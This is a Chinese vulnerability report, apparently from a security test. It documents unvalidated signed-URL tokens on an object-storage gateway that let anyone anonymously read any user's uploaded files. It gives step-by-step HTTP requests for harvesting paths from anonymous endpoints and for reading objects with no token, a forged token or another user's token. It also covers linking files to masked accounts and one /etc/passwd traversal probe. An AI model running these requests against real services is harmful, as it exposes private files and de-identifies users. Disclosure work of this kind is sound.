# 对象存储签名 URL 未校验：/s_api/os/plain/{biz}/{uid}/{file} 匿名任意读

## 一句话

下载网关 `GET /s_api/os/plain/{biz}/{uid}/{file}?e=<ts>&token=<base64>` 的 `e` / `token` 签名在边缘完全不校验，且 token 未绑定 uid/对象（同一 token 被下发到 72 个不同对象/25 个 uid）；任何人拿到路径即可读取任意用户的上传文件。路径本身由匿名业务接口直接下发，可批量读取，并可结合 uid + 掩码账号做身份对账。

## 前置条件

- 目标可达；无需任何账号、Cookie、Authorization、签名。
- 本机有 HTTP 代理时加 `--noproxy '*'`，否则可能拿到代理页/TLS 重置造成假阴性。
- 已知一个真实对象路径，或能从匿名业务接口响应里直接取（见下）。

## 路径来源（全部匿名，无需登录）

### a) 交易员广场（一次拿 9 个不同 uid）

```http
POST /copy-trade/square/traders/page HTTP/2
Host: <TARGET>
Content-Type: application/json

{"businessType":"FUTURE","sortBy":1,"periodDays":30,"pageNo":1,"pageSize":50,"nicknameKeyword":"","hideFull":false,"winRateGte50":false,"leadingDaysGte30":false}
```

判据：`200 application/json`，`data.rows[]` 每项同时带 `traderUid`、`nickname`、`avatarUrl`：

```json
{"traderUid":"97392432","nickname":"<昵称>","avatarUrl":"/s_api/os/plain/10001/97392432/54-WOaj....jpg?e=1794265703&token=<REDACTED>"}
```

### b) 活动分组列表（一次拿 72 条 URL / 25 个 uid，且 token 全同）

```http
GET /user/activity/promote/group_list?activityId=<id>&isMine=0&groupState=1&pageNum=1&pageSize=100000&activityState=5&isCarousel=1 HTTP/2
Host: <TARGET>
```

判据：`200 application/json`（实测 112292B），含 72 条 `/s_api/os/plain` 对象 URL（25 个不同 uid/文件名）。
关键：`distinct token` 仅 1 个 → 签名不绑定 uid/对象。
同时每条 `activityUserPOList` 下发 `userId + nickName(掩码邮箱/手机) + 头像路径`，可直接做身份对账。

### c) 抽奖活动参与者

`POST /user/activity/lottery/queryJoinerLotteryActivityInfo` 的返回体同样带 `/s_api/os/plain/10001/<uid>/<file>` 形态 URL。

## 复现步骤

### 1) 完全不带 query（无 e、无 token）

```http
GET /s_api/os/plain/10001/<uidA>/<file>.jpg HTTP/2
Host: <TARGET>
User-Agent: <浏览器 UA>
```

判据：

```http
HTTP/2 200
content-type: image/jpeg
content-length: 265851
x-amz-version-id: <...>
x-amz-server-side-encryption: AES256
via: 1.1 <...>.cloudfront.net (CloudFront)
```

落盘后 `md5` 与带签名读取完全一致。

### 2) 带原签名读取同对象（对照）

```http
GET /s_api/os/plain/10001/<uidA>/<file>.jpg?e=<ts>&token=<REDACTED> HTTP/2
Host: <TARGET>
```

判据：`200 image/jpeg` 同长度，md5 与第 1 步相同 → 签名对读取结果没有任何影响。

### 3) 四种方式一致性

对同一对象分别用：原 token / 仅 `e=9999999999` / 完全无 query / 伪造 `token=AAAA...`，实测全部 `200 + image/png + 同一长度 + 同一 md5`。

### 4) 跨 uid 复用 token

拿在 uidA 对象 URL 上出现的 token 去读 uidB 对象，仍 `200 + image/jpeg + 真实字节长度` → 签名未绑定对象/uid。

### 5) 批量跨用户

从 a)/b) 拿到 N 个不同 uid 的路径，逐个无 query 读取；实测 9 + 16 个不同 uid 全部 `200 + image/*`，大小 2867–274294B 不等。

### 6) 阴性对照（必做）

```http
GET /s_api/os/plain/10001/<uidA>/zzzznotexistQA7.png?e=<ts> HTTP/2
Host: <TARGET>
```

实测判据：

```http
HTTP/2 403
content-type: application/xml
content-length: 111

<Error><Code>AccessDenied</Code><Message>Access Denied</Message></Error>
```

（同一阴性对照若带上 token，实测是 `HTTP/2 200` + 同一份 XML 体。）
关键：**必须看 content-type 与 body，不能只看状态码**。

### 7) 路径穿越

```http
GET /s_api/os/plain/10001/<uid>/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd HTTP/2
Host: <TARGET>
```

判据：`HTTP/2 400`（Cloudflare），边缘归一化拦截，无目录穿越。

## 判定逻辑

| 观察 | 结论 |
|---|---|
| 无 token / 无 query / 伪造 token / 跨 uid 均 200 + image/* + 真实大小 | 签名参数未校验，任意对象可读 |
| 同对象的无签名与带签名结果 md5 完全一致 | 签名对内容读取零作用 |
| 一批 N 个对象只对应 1 个 distinct token | token 不绑定 uid/对象，签名机制形同虚设 |
| 不存在对象 → 403 或 200，但 content-type 为 application/xml + AccessDenied | 前面的 200 是真实字节，不是统一伪造 |
| 穿越 → 400 Cloudflare | 无目录穿越，影响面限于该前缀下对象 |

## 身份对账

`group_list` 的每条记录同时给出：

```
userId=2093574349109859329
nickName="n****9@hotmail.com"      ← 掩码邮箱/手机
avatar=/s_api/os/plain/10001/<uid>/<file>.png
```

`traders/page` 给出 `traderUid=<uid> / nickName=<昵称> / avatarUrl=<路径>`。
即：匿名接口下发的 uid + 掩码账号 + 头像路径三者天然绑定，读取到的文件可与具体用户对上。

## 失败常见原因

1. **只看 200 就下结论**：该网关对不存在对象也可能返回 200，必须校验 content-type/body。
2. **路径不是真实对象**：回 XML AccessDenied 不代表漏洞不成立，只代表该 key 不存在；先通过匿名接口拿真实路径。
3. **命中边缘缓存**：`x-cache: Hit from cloudfront` 时看到的是缓存副本；要观察源站行为时用未缓存路径或看 `cf-cache-status: MISS`。
4. **被边缘鉴权/跳登录**：若所有请求 403/302 且不是 XML 错误体，说明该前缀已加访问控制，与本文形态不同。
5. **代理干扰**：走本地代理可能返回代理页或 TLS 重置，造成假阴性。

## 影响与定级

- 任意匿名者可读取任意 uid 名下的上传对象，且对象路径可由匿名接口批量取得。
- 当前可见前缀下主要是头像图片，故定 medium；token 不绑定对象 + 身份可对账放大了影响（可批量确认"某人 = 某头像文件 = 某掩码账号"）。
- 若同一前缀/其他 biz 下存在 KYC 证件、聊天附件、导出文件、凭据文件，应直接上调至 high/critical。本轮未取得此类文件（未证明存在，不臆断）。

## 修复视角

- 边缘/源站校验 `e` 有效期与 `token` 签名，且签名必须覆盖 `biz + uid + file`。
- 对象不存在时返回 404，不要用 200 + XML 错误体。
- 上传路径不要由匿名业务接口直接下发可读 URL，改为按会话鉴权的短期签名。
- 匿名业务接口只应下发脱敏后的展示地址（签名 URL 按请求者身份单独签发）。